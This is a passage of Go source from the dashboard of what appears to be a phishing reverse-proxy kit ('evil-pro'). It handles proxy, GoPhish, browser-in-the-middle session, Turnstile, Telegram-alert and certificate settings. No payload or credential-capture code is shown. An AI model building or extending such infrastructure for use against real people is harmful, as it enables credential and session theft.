		c.SetGoPhishApiKey(value)
	case "gophish_insecure":
		c.SetGoPhishInsecureTLS(parseBool(value))
	case "proxy_type":
		c.SetProxyType(value)
	case "proxy_address":
		c.SetProxyAddress(value)
	case "proxy_port":
		p, err := strconv.Atoi(value)
		if err != nil {
			return err
		}
		c.SetProxyPort(p)
	case "proxy_username":
		c.SetProxyUsername(value)
	case "proxy_password":
		c.SetProxyPassword(value)
	case "bitm_max_sessions":
		n, err := strconv.Atoi(strings.TrimSpace(value))
		if err != nil || n < 0 || n > 32 {
			return fmt.Errorf("bitm_max_sessions must be 0-32 (0 = default 3)")
		}
		c.SetBitmMaxSessions(n)
		if ds.hp != nil && ds.hp.bitm != nil {
			ds.hp.bitm.mu.Lock()
			ds.hp.bitm.max = c.GetBitmMaxSessions()
			ds.hp.bitm.mu.Unlock()
		}
	case "proxy_enabled":
		enabled := parseBool(value)
		if ds.hp != nil {
			if err := ds.hp.setProxy(enabled, c.proxyConfig.Type, c.proxyConfig.Address, c.proxyConfig.Port, c.proxyConfig.Username, c.proxyConfig.Password); err != nil {
				return err
			}
		}
		c.EnableProxy(enabled)
	default:
		return fmt.Errorf("unknown config key: %s", key)
	}
	return nil
}

func (ds *DashboardServer) handleConfigTurnstile(w http.ResponseWriter, r *http.Request) {
	ds.opMu.Lock()
	defer ds.opMu.Unlock()
	var payload struct {
		SiteKey   string `json:"site_key"`
		SecretKey string `json:"secret_key"`
	}
	if err := readJSON(r, &payload); err != nil {
		jsonErr(w, 400, "invalid body")
		return
	}
	if payload.SiteKey == "" && payload.SecretKey == "" {
		ds.cfg.SetTurnstileKeys("", "")
		if ds.hp != nil {
			ds.hp.turnstile = false
		}
		writeJSON(w, 200, map[string]string{"status": "disabled"})
		return
	}
	ds.cfg.SetTurnstileKeys(payload.SiteKey, payload.SecretKey)
	if ds.hp != nil {
		ds.hp.turnstile = true
	}
	writeJSON(w, 200, map[string]string{"status": "enabled"})
}

// ===========================================================================
// integrations / cert
// ===========================================================================

func (ds *DashboardServer) handleTelegramTest(w http.ResponseWriter, r *http.Request) {
	chatid := ds.cfg.GetTelegramChatID()
	token := ds.cfg.GetTelegramBotToken()
	if chatid == "" || token == "" {
		jsonErr(w, 400, "telegram chat id or bot token not set")
		return
	}
	bot, err := tgbotapi.NewBotAPI(token)
	if err != nil {
		jsonErr(w, 400, "failed to create bot: "+err.Error())
		return
	}
	chatIDInt, err := strconv.ParseInt(chatid, 10, 64)
	if err != nil {
		jsonErr(w, 400, "invalid chat id")
		return
	}
	ts := TelegramMarkdownV2Escape(time.Now().Format("2006-01-02 15:04:05"))
	msg := tgbotapi.NewMessage(chatIDInt, "\U0001f680 *evil\\-pro dashboard test*\n\n\u2705 Telegram notifications are working\\.\n`"+ts+"`")
	msg.ParseMode = "MarkdownV2"
	msg.DisableWebPagePreview = true
	if _, err := bot.Send(msg); err != nil {
		jsonErr(w, 400, "send failed: "+err.Error())
		return
	}
	writeJSON(w, 200, map[string]string{"status": "sent"})
}

func (ds *DashboardServer) handleGoPhishTest(w http.ResponseWriter, r *http.Request) {
	if ds.hp == nil {
		jsonErr(w, 500, "proxy not available")
		return
	}
	if err := ds.hp.gophish.Setup(ds.cfg.GetGoPhishAdminUrl(), ds.cfg.GetGoPhishApiKey(), ds.cfg.GetGoPhishInsecureTLS()); err != nil {
		jsonErr(w, 400, err.Error())
		return
	}
	if err := ds.hp.gophish.Test(); err != nil {
		jsonErr(w, 400, err.Error())
		return
	}
	writeJSON(w, 200, map[string]string{"status": "ok"})
}

func (ds *DashboardServer) handleCertTest(w http.ResponseWriter, r *http.Request) {
	ds.opMu.Lock()
	defer ds.opMu.Unlock()
	ds.cfg.refreshActiveHostnames()
	ds.manageCerts(true)
	writeJSON(w, 200, map[string]interface{}{"status": "attempted", "cert": ds.certStatus()})
}

// ===========================================================================
// small utils
// ===========================================================================

func parseIntDefault(s string, def int) int {
	if s == "" {
		return def
	}
	n, err := strconv.Atoi(s)
	if err != nil {
		return def
	}
	return n
}

func parseBool(s string) bool {
	switch strings.ToLower(strings.TrimSpace(s)) {
	case "1", "true", "on", "yes", "enabled":
		return true
	}
	return false
}

func parseCertDER(der []byte) (*x509.Certificate, error) {
	return x509.ParseCertificate(der)
}
